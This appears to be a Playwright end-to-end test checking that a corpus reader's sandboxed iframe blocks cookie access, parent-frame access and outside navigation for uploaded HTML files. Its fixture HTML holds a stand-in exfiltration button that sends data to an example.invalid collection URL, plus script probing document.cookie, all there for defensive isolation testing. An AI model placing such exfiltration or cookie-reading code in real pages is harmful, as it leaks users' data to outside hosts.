import test from "node:test";
import { nextServer } from "../helpers/next-server.mjs";
import { browserRelay } from "../helpers/browser-relay.ts";
import assert from "node:assert/strict";
import { chromium, expect } from "@playwright/test";
import { createCloud } from "../helpers/cloud.mjs";
import { denseHtml } from "../helpers/dense-html.mjs";
import { zipEntries } from "../helpers/library-bundle.mjs";
import { DEMO_CORPUS_FOLDER_ID } from "../../shared/corpus.ts";
import { sha } from "../../server/corpus.ts";

test("direct HTML and archived HTML open the protected reader; atlas scripts work without external navigation or session access", async (t) => {
  const html = `<h1>Atlas de test</h1><button id="counter" onclick="this.textContent='Comparaison affichée'">Comparer</button>
    <a href="protocol.json">Protocole</a><a href="/#/documents">Documents du site</a><button id="probe" onclick="location.href='https://example.invalid/collect?data=FICTIONAL_TEST_CONTENT'">Tester l’isolation</button>
    <script>try{document.cookie;document.body.dataset.cookies='accessible'}catch{document.body.dataset.cookies='blocked'}
    try{parent.document.body;document.body.dataset.parent='accessible'}catch{document.body.dataset.parent='blocked'}</script>`;
  const originals = [
    ["Sources/atlas.html", Buffer.from(html)],
    ["Sources/protocol.json", Buffer.from('{"protocol":"verified"}')],
    [
      "Sources/archive.zip",
      zipEntries([
        ["atlas.html", Buffer.from(html).toString("base64")],
        [
          "protocol.json",
          Buffer.from('{"protocol":"archived"}').toString("base64"),
        ],
      ]),
    ],
    ["Sources/dense.html", Buffer.from(denseHtml)],
    ["Sources/deep.html", Buffer.from("<div>".repeat(60_000))],
  ];
  const files = originals.map(([path, bytes], i) => ({
    libraryId: `libfile_html${i}`,
    path,
    transportId: `file_html${i}`,
    revision: null,
    bytes: bytes.length,
    modifiedAt: "2026-10-25T09:00:00Z",
    mime: null,
  }));
  const manifest = {
    schema_version: 3,
    folder: { id: DEMO_CORPUS_FOLDER_ID, path: "/Corpus" },
    complete: true,
    files,
  };
  let apiPort, nextPort;
  // Route API requests directly, as production does. Next's build-time rewrites
  // retain the E2E backend port and must not reach another local test server.
  const relay = await browserRelay(0, (path) =>
    path.startsWith("/api/") || path === "/feed.xml" ? apiPort : nextPort,
  );
  t.after(
    () =>
      new Promise((resolve) => {
        relay.closeAllConnections();
        relay.close(resolve);
      }),
  );
  const base = `http://127.0.0.1:${relay.address().port}`;
  const { mf, reader, admin } = createCloud({
    oauth: { PUBLIC_APP_ORIGIN: base },
    outboundService: async (r) =>
      r.url.endsWith("/manifest")
        ? Response.json(manifest)
        : new Response(originals[Number(new URL(r.url).pathname.slice(1))][1]),
  });
  t.after(() => mf.dispose());
  const apiBase = String(await mf.ready).replace(/\/$/, "");
  apiPort = Number(new URL(apiBase).port);
  const ns = await mf.getDurableObjectNamespace("ARCHIVE");
  const stub = ns.get(ns.idFromName("cahier-de-corpus"));
  const started = await stub.corpusOperation("begin", {
    url: "https://fixtures.example.test/manifest",
  });
  const runId = started.run.id;
  for (let i = 0; i < files.length; i++) {
    const result = await stub.corpusOperation("file", {
      runId,
      libraryId: files[i].libraryId,
      url: `https://fixtures.example.test/${i}`,
      metadataAfter: files[i],
      sha256: sha(originals[i][1]),
    });
    assert.equal(result.received, true, result.error);
  }
  await stub.corpusOperation("commit", {
    runId,
    url: "https://fixtures.example.test/manifest",
  });
  const publication = await mf.dispatchFetch(apiBase + "/api/admin/publish", {
    method: "POST",
    headers: {
      authorization: `Bearer ${admin}`,
      "content-type": "application/json",
    },
    body: JSON.stringify({ corpusRunId: runId }),
  });
  assert.equal(publication.status, 200);
  for (const [path, original] of originals.slice(3)) {
    const file = (mode) =>
      mf.dispatchFetch(
        `${apiBase}/api/corpus/file?${new URLSearchParams({ path, snapshot: runId, mode })}`,
        {
          headers: {
            authorization: `Bearer ${admin}`,
            "sec-fetch-dest": "iframe",
            "sec-fetch-site": "same-origin",
          },
        },
      );
    const refused = await file("html");
    assert.equal(refused.status, 422);
    assert.deepEqual(await refused.json(), {
      error: "PREVIEW_TOO_LARGE_DOWNLOAD_ORIGINAL",
    });
    const download = await file("download");
    assert.deepEqual(Buffer.from(await download.arrayBuffer()), original);
  }
  nextPort = Number(new URL(await nextServer(t, 0, apiBase, base)).port);
  const browser = await chromium.launch({
    ...(process.env.CHROMIUM_PATH
      ? { executablePath: process.env.CHROMIUM_PATH }
      : {}),
  });
  t.after(() => browser.close());
  const page = await browser.newPage();
  const external = [];
  await page.route("**/*", (route) => {
    if (new URL(route.request().url()).origin === base) return route.continue();
    external.push(route.request().url());
    return route.abort(); // Never transmit even synthetic content outside this fixture.
  });
  await page.goto(base);
  await page.getByLabel("Clé d’accès").fill(reader);
  await page.getByRole("button", { name: "Accéder au carnet" }).click();
  await expect(page.getByLabel("Clé d’accès")).toHaveCount(0);
  for (const [path, member] of [
    ["Sources/atlas.html", ""],
    ["Sources/archive.zip", "atlas.html"],
  ]) {
    const query = new URLSearchParams({
      path,
      snapshot: runId,
      mode: "html",
      ...(member ? { member } : {}),
    });
    const directUrl = base + "/api/corpus/file?" + query;
    const redirect = page.waitForResponse(
      (r) => r.url() === directUrl && r.status() === 303,
    );
    await page.goto(directUrl);
    await redirect;
    await expect(page).toHaveURL(/\/corpus\?/);
    const frame = page.frameLocator(".corpus-frame");
    await expect(
      frame.getByRole("heading", { name: "Atlas de test" }),
    ).toBeVisible();
    await expect(frame.locator("body")).toHaveAttribute(
      "data-cookies",
      "blocked",
    );
    await expect(frame.locator("body")).toHaveAttribute(
      "data-parent",
      "blocked",
    );
    await frame.getByRole("button", { name: "Comparer", exact: true }).click();
    await expect(
      frame.getByRole("button", { name: "Comparaison affichée" }),
    ).toBeVisible();
    const blocked = page.waitForEvent("console", {
      predicate: (m) => m.text().includes("Content Security Policy"),
    });
    await frame.getByRole("button", { name: "Tester l’isolation" }).click();
    await blocked;
    assert.deepEqual(external, []);
    // A blocked navigation replaces the child document with a browser error.
    // Reopen the reader before separately exercising its internal links.
    await page.goto(directUrl);
    await frame.getByRole("link", { name: "Documents du site" }).click();
    await expect(page).toHaveURL(base + "/documents");
    await page.goto(directUrl);
    await frame.getByRole("link", { name: "Protocole" }).click();
    await expect(
      page.getByRole("region", { name: "Contenu du fichier" }),
    ).toContainText(member ? "archived" : "verified");
  }
  const download = await mf.dispatchFetch(
    base + "/api/corpus/file?path=Sources/atlas.html&mode=download",
    { headers: { authorization: `Bearer ${admin}` } },
  );
  assert.match(download.headers.get("content-disposition"), /^attachment/);
  assert.equal(
    sha(Buffer.from(await download.arrayBuffer())),
    sha(originals[0][1]),
  );
});
